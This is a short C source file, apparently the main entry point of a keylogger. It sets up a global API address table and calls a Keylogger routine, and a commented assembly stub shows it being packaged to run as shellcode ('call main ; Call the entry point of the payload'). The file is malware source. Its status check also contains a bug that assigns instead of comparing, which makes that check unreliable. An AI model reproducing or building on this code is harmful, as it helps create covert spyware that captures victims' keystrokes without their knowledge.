#include <stdio.h>
#include "keylogger.h"



//======================================================================================================

ADDRESS_TABLE GLOBAL_ADDRESS_TABLE{};

int main() {


	bool STATUS = InitAddressTable(&GLOBAL_ADDRESS_TABLE);
	if (STATUS = FALSE) {
		return 1;
	}

	Keylogger(&GLOBAL_ADDRESS_TABLE.msg, &GLOBAL_ADDRESS_TABLE.runThread);



    return 0;
}


/*
AlignRSP PROC
	push rsi ; Preserve RSI since we're stomping on it
	mov rsi, rsp ; Save the value of RSP so it can be restored
	and rsp, 0FFFFFFFFFFFFFFF0h ; Align RSP to 16 bytes
	sub rsp, 020h ; Allocate homing space for ExecutePayload
	call main ; Call the entry point of the payload
	mov rsp, rsi ; Restore the original value of RSP
	pop rsi ; Restore RSI
	ret ; Return to caller
AlignRSP ENDP
*/



